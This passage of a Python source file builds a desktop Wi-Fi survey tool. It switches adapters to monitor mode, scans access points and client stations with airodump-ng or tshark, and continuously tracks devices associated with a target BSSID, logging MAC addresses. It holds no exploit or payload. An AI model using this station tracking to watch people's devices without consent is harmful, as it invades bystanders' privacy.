#!/usr/bin/env python3
"""WiFi Lab: a complete single-file desktop application."""

from __future__ import annotations

import argparse
from collections.abc import Callable, Iterable
from concurrent.futures import ThreadPoolExecutor
from contextlib import suppress
import csv
from dataclasses import asdict, dataclass, replace
import io
import json
import logging
from logging.handlers import RotatingFileHandler
import math
import os
from pathlib import Path
import re
import shutil
import signal
import subprocess
import sys
import tempfile
import threading
import time
from types import TracebackType
from typing import Any, TypeVar

if __name__ == "__main__" and sys.version_info < (3, 10):
    version = ".".join(str(part) for part in sys.version_info[:3])
    print(
        f"WiFi Lab needs Python 3.10 or newer (found {version}). "
        "See the portable Python setup in README.md, then run ./launch.sh.",
        file=sys.stderr,
    )
    raise SystemExit(2)

try:
    import tkinter as tk
    from tkinter import messagebox, ttk
except ImportError:
    tk = None  # type: ignore[assignment]


PROJECT_ROOT = Path(__file__).resolve().parent
NETWORK_LOG = Path("tmp") / "networks.jsonl"
STATION_LOG = Path("tmp") / "stations.jsonl"
KNOWN_STATIONS = Path("tmp") / "known_stations.json"


# Data models


_BSSID_PATTERN = re.compile(r"^(?:[0-9A-F]{2}:){5}[0-9A-F]{2}$")


def normalize_bssid(value: str) -> str:
    """Return a canonical upper-case BSSID, or an empty string if invalid."""

    normalized = value.strip().replace("-", ":").upper()
    return normalized if _BSSID_PATTERN.fullmatch(normalized) else ""


@dataclass(frozen=True, slots=True)
class AdapterInfo:
    name: str
    mode: str
    enabled: bool
    scan_backend: str = ""
    mac_address: str = ""
    phy: str = ""
    explanation: str = ""
    fallback_backend: str = ""

    @property
    def can_scan(self) -> bool:
        return self.enabled and bool(self.scan_backend)

    @property
    def status_title(self) -> str:
        if self.can_scan:
            return "Adapter ready"
        if self.name:
            return "Adapter unavailable"
        return "No monitor-mode adapter detected"


@dataclass(frozen=True, slots=True)
class WiFiNetwork:
    ssid: str
    bssid: str
    channel: int
    signal_strength: int
    security: str
    last_seen: float
    signal_dbm: int | None = None

    def __post_init__(self) -> None:
        object.__setattr__(self, "ssid", self.ssid.strip())
        object.__setattr__(self, "bssid", normalize_bssid(self.bssid))
        object.__setattr__(self, "channel", max(0, int(self.channel)))
        object.__setattr__(
            self, "signal_strength", max(0, min(100, int(self.signal_strength)))
        )
        object.__setattr__(self, "security", self.security.strip() or "Unknown")

    @property
    def display_ssid(self) -> str:
        return self.ssid or "Hidden network"

    @classmethod
    def now(
        cls,
        *,
        ssid: str,
        bssid: str,
        channel: int,
        signal_strength: int,
        security: str,
        signal_dbm: int | None = None,
    ) -> "WiFiNetwork":
        return cls(
            ssid=ssid,
            bssid=bssid,
            channel=channel,
            signal_strength=signal_strength,
            security=security,
            last_seen=time.time(),
            signal_dbm=signal_dbm,
        )


@dataclass(frozen=True, slots=True)
class WiFiStation:
    mac: str
    bssid: str
    channel: int
    signal_strength: int
    last_seen: float
    signal_dbm: int | None = None
    randomized: bool = False

    def __post_init__(self) -> None:
        object.__setattr__(self, "mac", normalize_bssid(self.mac))
        object.__setattr__(self, "bssid", normalize_bssid(self.bssid))
        object.__setattr__(self, "channel", max(0, int(self.channel)))
        object.__setattr__(
            self, "signal_strength", max(0, min(100, int(self.signal_strength)))
        )

    @classmethod
    def now(
        cls,
        *,
        mac: str,
        bssid: str,
        channel: int,
        signal_strength: int,
        signal_dbm: int | None = None,
        randomized: bool = False,
    ) -> "WiFiStation":
        return cls(
            mac=mac,
            bssid=bssid,
            channel=channel,
            signal_strength=signal_strength,
            last_seen=time.time(),
            signal_dbm=signal_dbm,
            randomized=randomized,
        )


def save_network(network: WiFiNetwork, path: Path) -> None:
    """Append one access-point observation to the local JSON Lines file."""

    record = json.dumps(asdict(network), ensure_ascii=False, allow_nan=False)
    path.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as output:
        output.write(record + "\n")


def is_locally_administered(mac: str) -> bool:
    """True if the MAC's U/L bit is set (typically MAC randomization)."""

    try:
        first = int(mac.split(":", 1)[0], 16)
    except (ValueError, IndexError):
        return False
    return bool(first & 0x02)


def load_known_stations(path: Path) -> set[str]:
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (FileNotFoundError, json.JSONDecodeError, OSError):
        return set()
    if not isinstance(data, list):
        return set()
    return {str(item).upper() for item in data if isinstance(item, str)}


def save_known_stations(macs: set[str], path: Path) -> None:
    path.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    path.write_text(json.dumps(sorted(macs)), encoding="utf-8")


def save_station(station: WiFiStation, path: Path) -> None:
    """Append one station observation to the local JSON Lines file."""

    record = json.dumps(asdict(station), ensure_ascii=False, allow_nan=False)
    path.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as output:
        output.write(record + "\n")


# Configuration
class ConfigurationError(ValueError):
    """Raised when the application configuration cannot be loaded."""


def _integer(
    source: dict[str, Any], name: str, default: int, minimum: int, maximum: int
) -> int:
    value = source.get(name, default)
    if isinstance(value, bool) or not isinstance(value, int):
        raise ConfigurationError(f"'{name}' must be an integer.")
    if not minimum <= value <= maximum:
        raise ConfigurationError(
            f"'{name}' must be between {minimum} and {maximum}."
        )
    return value


def _string(source: dict[str, Any], name: str, default: str = "") -> str:
    value = source.get(name, default)
    if not isinstance(value, str):
        raise ConfigurationError(f"'{name}' must be a string.")
    return value.strip()


@dataclass(frozen=True, slots=True)
class AppConfig:
    application_name: str
    window_width: int
    window_height: int
    preferred_monitor_interface: str
    preferred_monitor_backend: str
    scan_timeout_seconds: int
    theme: str = "dark"


def load_config(path: str | Path) -> AppConfig:
    config_path = Path(path)
    try:
        raw = json.loads(config_path.read_text(encoding="utf-8"))
    except FileNotFoundError as exc:
        raise ConfigurationError(f"Configuration file not found: {config_path}") from exc
    except json.JSONDecodeError as exc:
        raise ConfigurationError(
            f"Invalid JSON in {config_path.name} at line {exc.lineno}: {exc.msg}"
        ) from exc
    except OSError as exc:
        raise ConfigurationError(f"Could not read {config_path}: {exc}") from exc

    if not isinstance(raw, dict):
        raise ConfigurationError("The configuration root must be a JSON object.")

    monitor_backend = _string(
        raw, "preferred_monitor_backend", "auto"
    ).lower()
    if monitor_backend not in {"auto", "airodump-ng", "tshark"}:
        raise ConfigurationError(
            "'preferred_monitor_backend' must be 'auto', 'airodump-ng', or 'tshark'."
        )

    return AppConfig(
        application_name=_string(raw, "application_name", "WiFi Lab") or "WiFi Lab",
        window_width=_integer(raw, "window_width", 800, 680, 1920),
        window_height=_integer(raw, "window_height", 720, 600, 1200),
        preferred_monitor_interface=_string(
            raw, "preferred_monitor_interface", "wlan0mon"
        ),
        preferred_monitor_backend=monitor_backend,
        scan_timeout_seconds=_integer(raw, "scan_timeout_seconds", 15, 3, 120),
        theme=_string(raw, "theme", "dark").lower(),
    )


# Wireless adapter discovery


CommandRunner = Callable[..., subprocess.CompletedProcess]

# Linux wireless link types used by existing monitor interfaces.
_MONITOR_LINK_TYPES = {801, 802, 803}


class AdapterManager:
    """Find an existing monitor interface and a compatible passive scanner."""

    def __init__(
        self,
        preferred_interface: str = "wlan0mon",
        preferred_monitor_backend: str = "auto",
        *,
        runner: CommandRunner = subprocess.run,
        command_exists: Callable[[str], str | None] = shutil.which,
        sys_class_net: Path = Path("/sys/class/net"),
        logger: logging.Logger | None = None,
    ) -> None:
        self.preferred_interface = preferred_interface
        self.preferred_monitor_backend = preferred_monitor_backend
        self._runner = runner
        self._command_exists = command_exists
        self._sys_class_net = sys_class_net
        self._logger = logger or logging.getLogger(__name__)

    def detect(self) -> AdapterInfo:
        interfaces = {row[0]: row for row in self._from_sysfs()}
        interfaces.update((row[0], row) for row in self._from_iw())
        monitors = [row for row in interfaces.values() if row[1] == "monitor"]
        if not monitors:
            return AdapterInfo(
                name="",
                mode="unknown",
                enabled=False,
                explanation="Scan again once a monitor-mode interface is ready.",
            )

        enabled_interfaces = {name: self._is_enabled(name) for name in interfaces}
        # A channel-hopping survey could retune an active sibling on the same radio.
        active_peer_phys = [
            phy for name, mode, phy, _ in interfaces.values()
            if mode != "monitor" and enabled_interfaces[name]
        ]
        candidates: list[AdapterInfo] = []
        for name, mode, phy, iw_mac in monitors:
            enabled = enabled_interfaces[name]
            shared_radio = any(
                not phy or not peer_phy or peer_phy == phy for peer_phy in active_peer_phys
            )
            backends = self._choose_backends(shared_radio) if enabled else []
            backend = backends[0] if backends else ""
            if not enabled:
                explanation = f"{name} exists but is down. Enable it before scanning."
            elif backend == "tshark":
                explanation = f"{name} is ready for passive discovery on its current channel."
            elif backend:
                explanation = f"{name} is ready for passive discovery with {backend}."
            elif shared_radio:
                explanation = (
                    f"{name} shares its radio with another active interface. "
                    "Install tshark for a current-channel scan."
                )
            elif self.preferred_monitor_backend == "tshark":
                explanation = "Install tshark for a current-channel scan."
            else:
                explanation = (
                    f"{name} is in monitor mode. Install tshark or make airodump-ng available."
                )
            candidates.append(
                AdapterInfo(
                    name=name,
                    mode=mode,
                    enabled=enabled,
                    scan_backend=backend,
                    mac_address=iw_mac or self._read_mac(name),
                    phy=phy,
                    explanation=explanation,
                    fallback_backend=backends[1] if len(backends) > 1 else "",
                )
            )

        usable = [item for item in candidates if item.can_scan]
        return min(
            usable or candidates,
            key=lambda item: item.name != self.preferred_interface,
        )

    def _from_iw(self) -> list[tuple[str, str, str, str]]:
        if not self._command_exists("iw"):
            return []
        try:
            result = self._runner(
                ["iw", "dev"],
                capture_output=True,
                text=True,
                timeout=4,
                check=False,
            )
        except (OSError, subprocess.SubprocessError) as exc:
            self._logger.debug("Could not query iw: %s", exc)
            return []
        if result.returncode != 0:
            self._logger.debug("iw dev failed: %s", result.stderr.strip())
            return []
        return parse_iw_interfaces(result.stdout)

    def _from_sysfs(self) -> list[tuple[str, str, str, str]]:
        try:
            paths = sorted(self._sys_class_net.iterdir(), key=lambda path: path.name)
        except OSError as exc:
            self._logger.debug("Could not inspect sysfs adapters: %s", exc)
            return []
        interfaces: list[tuple[str, str, str, str]] = []
        for path in paths:
            try:
                link_type = int((path / "type").read_text().strip())
            except (OSError, ValueError):
                link_type = 0
            monitor = link_type in _MONITOR_LINK_TYPES
            phy_link = path / "phy80211"
            if monitor or (path / "wireless").exists() or phy_link.exists():
                phy = phy_link.resolve().name if phy_link.is_symlink() else ""
                mode = "monitor" if monitor else "unknown"
                interfaces.append((path.name, mode, phy, self._read_mac(path.name)))
        return interfaces

    def _is_enabled(self, name: str) -> bool:
        try:
            flags = (self._sys_class_net / name / "flags").read_text().strip()
            return bool(int(flags, 16) & 1)  # IFF_UP, even without carrier.
        except (OSError, ValueError):
            pass
        if self._command_exists("ip"):
            try:
                result = self._runner(
                    ["ip", "-json", "link", "show", "dev", name],
                    capture_output=True,
                    text=True,
                    timeout=3,
                    check=False,
                )
                if result.returncode == 0:
                    data = json.loads(result.stdout)
                    if data:
                        flags = {str(flag).upper() for flag in data[0].get("flags", [])}
                        return "UP" in flags
            except (OSError, ValueError, subprocess.SubprocessError) as exc:
                self._logger.debug("Could not inspect link state for %s: %s", name, exc)
        try:
            state = (self._sys_class_net / name / "operstate").read_text().strip()
            return state.lower() not in {"down", "notpresent", "lowerlayerdown"}
        except OSError:
            return False

    def _read_mac(self, name: str) -> str:
        try:
            return (self._sys_class_net / name / "address").read_text().strip().upper()
        except OSError:
            return ""

    def _choose_backends(self, shared_radio: bool) -> list[str]:
        if shared_radio or self.preferred_monitor_backend == "tshark":
            choices = ("tshark",)
        else:
            choices = ("airodump-ng", "tshark")
        return [name for name in choices if self._command_exists(name)]


def parse_iw_interfaces(output: str) -> list[tuple[str, str, str, str]]:
    """Parse ``iw dev`` output into name/mode/phy/MAC tuples."""

    interfaces: list[dict[str, str]] = []
    current_phy = ""
    current: dict[str, str] | None = None
    for raw_line in output.splitlines():
        line = raw_line.strip()
        phy_match = re.fullmatch(r"phy#(\d+)", line)
        if phy_match:
            current_phy = f"phy{phy_match.group(1)}"
            continue
        if line.startswith("Interface "):
            if current:
                interfaces.append(current)
            current = {
                "name": line.split(maxsplit=1)[1],
                "mode": "unknown",
                "phy": current_phy,
                "mac": "",
            }
            continue
        if current is None:
            continue
        if line.startswith("type "):
            current["mode"] = line.split(maxsplit=1)[1].lower()
        elif line.startswith("addr "):
            current["mac"] = line.split(maxsplit=1)[1].upper()
    if current:
        interfaces.append(current)
    return [
        (item["name"], item["mode"], item["phy"], item["mac"])
        for item in interfaces
    ]


def ensure_monitor_interface(
    preferred: str, logger: logging.Logger
) -> str | None:
    """Best-effort: make sure a monitor-mode interface exists.

    Returns the monitor interface name if one is (or was made) available,
    otherwise None. Never raises; logs reasons instead.

    Prefers an already-existing monitor VIF; otherwise tries
    `airmon-ng start <base>`, falling back to
    `iw dev <base> set type monitor` + `ip link set <base> up`.

    Must run with CAP_NET_ADMIN (typically: launch with sudo).
    """
    sys_class_net = Path("/sys/class/net")

    def _type_of(name: str) -> int:
        try:
            return int((sys_class_net / name / "type").read_text().strip())
        except (OSError, ValueError):
            return -1

    # 1. Reuse an existing monitor interface if there is one.
    try:
        for path in sorted(sys_class_net.iterdir()):
            if _type_of(path.name) in _MONITOR_LINK_TYPES:
                logger.info("Reusing existing monitor interface %s", path.name)
                return path.name
    except OSError as exc:
        logger.debug("Could not inspect /sys/class/net: %s", exc)

    # 2. Find a managed wireless interface to convert.
    base: str | None = None
    try:
        for path in sorted(sys_class_net.iterdir()):
            if not ((path / "wireless").exists() or (path / "phy80211").exists()):
                continue
            if _type_of(path.name) == 1:  # ARPHRD_ETHER -> managed
                base = path.name
                break
    except OSError as exc:
        logger.debug("Could not enumerate wireless interfaces: %s", exc)
    if base is None:
        logger.warning("No managed wireless interface found to convert")
        return None

    # 3a. airmon-ng path (creates a VIF, usually <base>mon).
    if shutil.which("airmon-ng"):
        try:
            # Stop NetworkManager/wpa_supplicant from fighting us over the radio.
            subprocess.run(
                ["airmon-ng", "check", "kill"],
                capture_output=True, text=True, timeout=10, check=False,
            )
            result = subprocess.run(
                ["airmon-ng", "start", base],
                capture_output=True, text=True, timeout=20, check=False,
            )
        except (OSError, subprocess.SubprocessError) as exc:
            logger.warning("airmon-ng failed to launch: %s", exc)
        else:
            if result.returncode == 0:
                # Re-scan sysfs for the new VIF.
                try:
                    for path in sys_class_net.iterdir():
                        if _type_of(path.name) in _MONITOR_LINK_TYPES:
                            with suppress(OSError, subprocess.SubprocessError):
                                subprocess.run(
                                    ["ip", "link", "set", path.name, "up"],
                                    capture_output=True, timeout=5, check=False,
                                )
                            logger.info(
                                "airmon-ng started monitor interface %s", path.name
                            )
                            return path.name
                except OSError:
                    pass
            else:
                logger.warning(
                    "airmon-ng start %s failed: %s",
                    base,
                    (result.stderr or result.stdout).strip()[:300],
                )

    # 3b. iw in-place fallback.
    if shutil.which("iw"):
        try:
            subprocess.run(
                ["ip", "link", "set", base, "down"],
                capture_output=True, timeout=5, check=False,
            )
            subprocess.run(
                ["iw", "dev", base, "set", "type", "monitor"],
                capture_output=True, timeout=5, check=True,
            )
            subprocess.run(
                ["ip", "link", "set", base, "up"],
                capture_output=True, timeout=5, check=True,
            )
        except (OSError, subprocess.SubprocessError) as exc:
            logger.warning("iw monitor-mode conversion failed: %s", exc)
            return None
        logger.info("Converted %s to monitor mode in place", base)
        return base

    logger.warning("Neither airmon-ng nor iw is available")
    return None


# Wi-Fi scanning
class ScannerError(RuntimeError):
    """A user-facing Wi-Fi discovery failure."""


@dataclass(frozen=True, slots=True)
class ScanReport:
    networks: list[WiFiNetwork]
    backend: str
    fallback_from: str = ""


class NetworkScanner:
    def __init__(
        self,
        timeout_seconds: int = 15,
        *,
        runner: CommandRunner = subprocess.run,
        logger: logging.Logger | None = None,
    ) -> None:
        self.timeout_seconds = timeout_seconds
        self._runner = runner
        self._logger = logger or logging.getLogger(__name__)

    def scan_with_fallback(self, adapter: AdapterInfo) -> ScanReport:
        try:
            return ScanReport(self.scan(adapter), adapter.scan_backend)
        except ScannerError as first_error:
            if not adapter.fallback_backend:
                raise
            self._logger.info(
                "Trying %s after scan failure: %s", adapter.fallback_backend, first_error
            )
            alternate = replace(
                adapter, scan_backend=adapter.fallback_backend, fallback_backend=""
            )
            try:
                return ScanReport(
                    self.scan(alternate), alternate.scan_backend, adapter.scan_backend
                )
            except ScannerError as second_error:
                raise ScannerError(f"{first_error} Fallback: {second_error}") from second_error

    def scan(self, adapter: AdapterInfo) -> list[WiFiNetwork]:
        if adapter.mode != "monitor":
            raise ScannerError("Passive capture requires an existing monitor-mode interface.")
        if not adapter.can_scan:
            raise ScannerError(adapter.explanation or "The Wi-Fi adapter is not ready.")
        self._logger.info(
            "Starting scan on %s using %s", adapter.name, adapter.scan_backend
        )
        if adapter.scan_backend == "tshark":
            networks = self._scan_tshark(adapter.name)
        elif adapter.scan_backend == "airodump-ng":
            networks = self._scan_airodump(adapter.name)
        else:
            raise ScannerError(f"Unsupported scan backend: {adapter.scan_backend}")
        result = deduplicate_networks(networks)
        self._logger.info("Scan completed with %d unique access points", len(result))
        return result

    def scan_stations_with_fallback(self, adapter: AdapterInfo) -> ScanReport:
        try:
            return ScanReport(
                self._scan_stations(adapter), adapter.scan_backend, ""
            )
        except ScannerError as first_error:
            if not adapter.fallback_backend:
                raise
            self._logger.info(
                "Trying %s after station scan failure: %s",
                adapter.fallback_backend,
                first_error,
            )
            alternate = replace(
                adapter, scan_backend=adapter.fallback_backend, fallback_backend=""
            )
            try:
                return ScanReport(
                    self._scan_stations(alternate),
                    alternate.scan_backend,
                    adapter.scan_backend,
                )
            except ScannerError as second_error:
                raise ScannerError(
                    f"{first_error} Fallback: {second_error}"
                ) from second_error

    def scan_stations(self, adapter: AdapterInfo) -> list[WiFiStation]:
        if adapter.mode != "monitor":
            raise ScannerError("Passive capture requires an existing monitor-mode interface.")
        if not adapter.can_scan:
            raise ScannerError(adapter.explanation or "The Wi-Fi adapter is not ready.")
        self._logger.info(
            "Starting station scan on %s using %s", adapter.name, adapter.scan_backend
        )
        if adapter.scan_backend == "tshark":
            stations = self._stations_tshark(adapter.name)
        elif adapter.scan_backend == "airodump-ng":
            stations = self._stations_airodump(adapter.name)
        else:
            raise ScannerError(f"Unsupported scan backend: {adapter.scan_backend}")
        result = deduplicate_stations(stations)
        self._logger.info("Station scan completed with %d unique stations", len(result))
        return result

    # Internal alias used by the UI when the effective backend is already known.
    def _scan_stations(self, adapter: AdapterInfo) -> list[WiFiStation]:
        return self.scan_stations(adapter)

    def _scan_tshark(self, interface: str) -> list[WiFiNetwork]:
        command = [
            "tshark",
            "-n",
            "-i",
            interface,
            "-a",
            f"duration:{self.timeout_seconds}",
            "-f",
            "type mgt subtype beacon",
            "-T",
            "fields",
            "-E",
            "separator=/t",
            "-E",
            "quote=d",
            "-E",
            "occurrence=a",
            "-E",
            "aggregator=,",
            "-e",
            "frame.time_epoch",
            "-e",
            "wlan.bssid",
            "-e",
            "wlan.ssid",
            "-e",
            "wlan.ds.current_channel",
            "-e",
            "radiotap.channel.freq",
            "-e",
            "radiotap.dbm_antsignal",
            "-e",
            "wlan.fixed.capabilities.privacy",
            "-e",
            "wlan.rsn.version",
            "-e",
            "wlan.rsn.akms.type",
        ]
        result = self._run(command, timeout=self.timeout_seconds + 8)
        if result.returncode != 0:
            detail = _safe_error(result.stderr)
            reason = result.stderr.casefold()
            if "permission" in reason or "operation not permitted" in reason:
                detail += (
                    " Check your desktop user's Wireshark capture permissions."
                )
            raise ScannerError(f"Passive monitor scan failed. {detail}")
        return parse_tshark_output(result.stdout)

    def _scan_airodump(self, interface: str) -> list[WiFiNetwork]:
        with tempfile.TemporaryDirectory(prefix="wifi-lab-") as directory:
            prefix = Path(directory) / "scan"
            command = [
                "airodump-ng",
                "--write",
                str(prefix),
                "--output-format",
                "csv",
                "--band",
                "abg",
                "--write-interval",
                "1",
                interface,
            ]
            duration_reached = False
            try:
                process = subprocess.Popen(
                    command,
                    stdin=subprocess.DEVNULL,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.PIPE,
                    text=True,
                    start_new_session=True,
                )
                try:
                    _, stderr = process.communicate(timeout=self.timeout_seconds)
                except subprocess.TimeoutExpired:
                    duration_reached = True
                    # The passive channel hopper can fork a helper. Signal only
                    # the process group started for this scan.
                    with suppress(ProcessLookupError):
                        os.killpg(process.pid, signal.SIGINT)
                    try:
                        _, stderr = process.communicate(timeout=3)
                    except subprocess.TimeoutExpired:
                        with suppress(ProcessLookupError):
                            os.killpg(process.pid, signal.SIGKILL)
                        _, stderr = process.communicate(timeout=2)
            except (OSError, subprocess.SubprocessError) as exc:
                raise ScannerError(f"Could not start passive monitor scan: {exc}") from exc

            csv_files = sorted(Path(directory).glob("scan-*.csv"))
            if not csv_files or (not duration_reached and process.returncode != 0):
                detail = _safe_error(stderr or "")
                if "permission" in detail.lower() or "root" in detail.lower():
                    detail += " Check capture permissions for your desktop user."
                raise ScannerError(f"Channel-hopping monitor scan failed. {detail}")
            try:
                content = csv_files[-1].read_text(encoding="utf-8", errors="replace")
            except OSError as exc:
                raise ScannerError(f"Could not read passive scan results: {exc}") from exc
            return parse_airodump_csv(content)

    def _stations_tshark(self, interface: str) -> list[WiFiStation]:
        # Capture management frames (probe/assoc/auth) from stations, keyed on
        # wlan.sa. Management-only is quieter than including data frames.
        command = [
            "tshark",
            "-n",
            "-i",
            interface,
            "-a",
            f"duration:{self.timeout_seconds}",
            "-f",
            "type mgt",
            "-T",
            "fields",
            "-E",
            "separator=/t",
            "-E",
            "quote=d",
            "-E",
            "occurrence=a",
            "-E",
            "aggregator=,",
            "-e",
            "frame.time_epoch",
            "-e",
            "wlan.sa",
            "-e",
            "wlan.bssid",
            "-e",
            "wlan.ds.current_channel",
            "-e",
            "radiotap.channel.freq",
            "-e",
            "radiotap.dbm_antsignal",
        ]
        result = self._run(command, timeout=self.timeout_seconds + 8)
        if result.returncode != 0:
            detail = _safe_error(result.stderr)
            reason = result.stderr.casefold()
            if "permission" in reason or "operation not permitted" in reason:
                detail += (
                    " Check your desktop user's Wireshark capture permissions."
                )
            raise ScannerError(f"Passive station scan failed. {detail}")
        return parse_tshark_stations(result.stdout)

    def _stations_airodump(self, interface: str) -> list[WiFiStation]:
        with tempfile.TemporaryDirectory(prefix="wifi-lab-") as directory:
            prefix = Path(directory) / "scan"
            command = [
                "airodump-ng",
                "--write",
                str(prefix),
                "--output-format",
                "csv",
                "--band",
                "abg",
                "--write-interval",
                "1",
                interface,
            ]
            duration_reached = False
            try:
                process = subprocess.Popen(
                    command,
                    stdin=subprocess.DEVNULL,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.PIPE,
                    text=True,
                    start_new_session=True,
                )
                try:
                    _, stderr = process.communicate(timeout=self.timeout_seconds)
                except subprocess.TimeoutExpired:
                    duration_reached = True
                    with suppress(ProcessLookupError):
                        os.killpg(process.pid, signal.SIGINT)
                    try:
                        _, stderr = process.communicate(timeout=3)
                    except subprocess.TimeoutExpired:
                        with suppress(ProcessLookupError):
                            os.killpg(process.pid, signal.SIGKILL)
                        _, stderr = process.communicate(timeout=2)
            except (OSError, subprocess.SubprocessError) as exc:
                raise ScannerError(f"Could not start passive monitor scan: {exc}") from exc

            csv_files = sorted(Path(directory).glob("scan-*.csv"))
            if not csv_files or (not duration_reached and process.returncode != 0):
                detail = _safe_error(stderr or "")
                if "permission" in detail.lower() or "root" in detail.lower():
                    detail += " Check capture permissions for your desktop user."
                raise ScannerError(f"Channel-hopping station scan failed. {detail}")
            try:
                content = csv_files[-1].read_text(encoding="utf-8", errors="replace")
            except OSError as exc:
                raise ScannerError(
                    f"Could not read passive station results: {exc}"
                ) from exc
            return parse_airodump_stations(content)

    def _run(
        self, command: list[str], *, timeout: int
    ) -> subprocess.CompletedProcess[str]:
        try:
            return self._runner(
                command,
                capture_output=True,
                text=True,
                timeout=timeout,
                check=False,
            )
        except subprocess.TimeoutExpired as exc:
            raise ScannerError(
                f"The scan did not finish within {self.timeout_seconds} seconds."
            ) from exc
        except OSError as exc:
            raise ScannerError(f"Could not run {command[0]}: {exc}") from exc

    # ------------------------------------------------------------------
    # Continuous station streaming (used after an AP has been selected).
    # ------------------------------------------------------------------
    def stream_stations(
        self,
        adapter: AdapterInfo,
        target_bssid: str,
        on_station: Callable[[WiFiStation], None],
        stop_event: threading.Event,
    ) -> None:
        """Run a long-lived tshark capture and call ``on_station`` for each
        observed frame whose ``wlan.bssid`` matches ``target_bssid``.

        Unlike ``scan_stations`` this does **not** deduplicate — every frame
        produces a callback. Returns when ``stop_event`` is set or tshark exits.

        The capture filter is ``wlan addr3 <target>``, which matches every
        frame addressed to or from the AP's BSSID — including data frames
        from idle-but-associated stations. This is wider than the one-shot
        station scan (which uses ``type mgt``) precisely because continuous
        presence tracking needs to see null-data and QoS-null frames that
        idle clients use as keepalives.
        """

        if adapter.mode != "monitor":
            raise ScannerError(
                "Continuous monitoring requires a monitor-mode interface."
            )
        target = normalize_bssid(target_bssid)
        if not target:
            raise ScannerError("Continuous monitoring needs a valid target BSSID.")
        if not shutil.which("tshark"):
            raise ScannerError(
                "Continuous per-station monitoring requires tshark. "
                "Install tshark or use a non-streaming scan."
            )

        # No -a duration: we run until stop_event is set. -l keeps stdout
        # line-buffered so we see frames as they arrive.
        command = [
            "tshark",
            "-n",
            "-l",
            "-i",
            adapter.name,
            "-f",
            f"wlan addr3 {target}",
            "-T",
            "fields",
            "-E",
            "separator=/t",
            "-E",
            "quote=d",
            "-E",
            "occurrence=a",
            "-E",
            "aggregator=,",
            "-e",
            "frame.time_epoch",
            "-e",
            "wlan.sa",
            "-e",
            "wlan.bssid",
            "-e",
            "wlan.ds.current_channel",
            "-e",
            "radiotap.channel.freq",
            "-e",
            "radiotap.dbm_antsignal",
        ]
        self._logger.info(
            "Starting continuous station stream on %s for %s",
            adapter.name,
            target,
        )
        process: subprocess.Popen[str] | None = None
        try:
            process = subprocess.Popen(
                command,
                stdin=subprocess.DEVNULL,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                bufsize=1,  # line-buffered
                start_new_session=True,
            )
            assert process.stdout is not None
            for line in process.stdout:
                if stop_event.is_set():
                    break
                row = parse_tshark_station_row(line)
                if row is None:
                    continue
                # Only report frames whose associated AP is our target.
                if row.bssid != target:
                    continue
                try:
                    on_station(row)
                except Exception:  # never let a user hook kill the stream
                    self._logger.exception(
                        "on_station callback failed for %s", row.mac
                    )
        except OSError as exc:
            raise ScannerError(
                f"Could not start continuous tshark capture: {exc}"
            ) from exc
        finally:
            if process is not None and process.poll() is None:
                with suppress(ProcessLookupError):
                    os.killpg(process.pid, signal.SIGINT)
                try:
                    process.wait(timeout=3)
                except subprocess.TimeoutExpired:
                    with suppress(ProcessLookupError):
                        os.killpg(process.pid, signal.SIGKILL)
                    with suppress(subprocess.TimeoutExpired):
                        process.wait(timeout=2)
            self._logger.info("Continuous station stream stopped for %s", target)


def _safe_error(stderr: str) -> str:
    lines = [line.strip() for line in stderr.splitlines() if line.strip()]
    if not lines:
        return "Check that the interface is enabled and available."
    # Tool diagnostics can be extremely long; the UI only needs the final reason.
    return lines[-1][:300]


def parse_tshark_output(output: str) -> list[WiFiNetwork]:
    networks: list[WiFiNetwork] = []
    reader = csv.reader(io.StringIO(output), delimiter="\t", quotechar='"')
    for row in reader:
        if len(row) < 9:
            continue
        (
            timestamp_text,
            bssid,
            ssid,
            channel_text,
            frequency_text,
            signal_text,
            privacy_text,
            rsn_text,
            akm_text,
        ) = row[:9]
        normalized = normalize_bssid(bssid)
        if not normalized:
            continue
        signal_dbm = _first_int(signal_text, default=-100)
        channel = _to_int(channel_text) or frequency_to_channel(
            _to_int(frequency_text)
        )
        security = _monitor_security(privacy_text, rsn_text, akm_text)
        timestamp = _to_float(timestamp_text, time.time())
        networks.append(
            WiFiNetwork(
                ssid=_decode_tshark_ssid(ssid),
                bssid=normalized,
                channel=channel,
                signal_strength=dbm_to_percent(signal_dbm),
                security=security,
                last_seen=timestamp,
                signal_dbm=signal_dbm,
            )
        )
    return networks


def parse_tshark_station_row(line: str) -> WiFiStation | None:
    """Parse a single line of tshark fields output into a WiFiStation.

    Returns None for blank/header/malformed lines. Unlike the batch
    ``parse_tshark_stations`` this is safe to call per line for streaming.
    """

    line = line.rstrip("\r\n")
    if not line or line.startswith("Running as user") or line.startswith("Capturing on"):
        return None
    try:
        row = next(csv.reader(io.StringIO(line), delimiter="\t", quotechar='"'))
    except (StopIteration, csv.Error):
        return None
    if len(row) < 6:
        return None
    (
        _timestamp_text,
        sa,
        bssid,
        channel_text,
        frequency_text,
        signal_text,
    ) = row[:6]
    mac = normalize_bssid(sa)
    if not mac or mac == "FF:FF:FF:FF:FF:FF":
        return None
    bssid_norm = normalize_bssid(bssid)
    if bssid_norm and mac == bssid_norm:
        return None
    signal_dbm = _first_int(signal_text, default=-100)
    channel = _to_int(channel_text) or frequency_to_channel(
        _to_int(frequency_text)
    )
    return WiFiStation.now(
        mac=mac,
        bssid=bssid_norm,
        channel=channel,
        signal_strength=dbm_to_percent(signal_dbm),
        signal_dbm=signal_dbm,
        randomized=is_locally_administered(mac),
    )


def parse_tshark_stations(output: str) -> list[WiFiStation]:
    stations: list[WiFiStation] = []
    reader = csv.reader(io.StringIO(output), delimiter="\t", quotechar='"')
    for row in reader:
        if len(row) < 6:
            continue
        (
            _timestamp_text,
            sa,
            bssid,
            channel_text,
            frequency_text,
            signal_text,
        ) = row[:6]
        mac = normalize_bssid(sa)
        if not mac or mac == "FF:FF:FF:FF:FF:FF":
            continue
        bssid_norm = normalize_bssid(bssid)
        # Skip frames transmitted by the AP itself.
        if bssid_norm and mac == bssid_norm:
            continue
        signal_dbm = _first_int(signal_text, default=-100)
        channel = _to_int(channel_text) or frequency_to_channel(
            _to_int(frequency_text)
        )
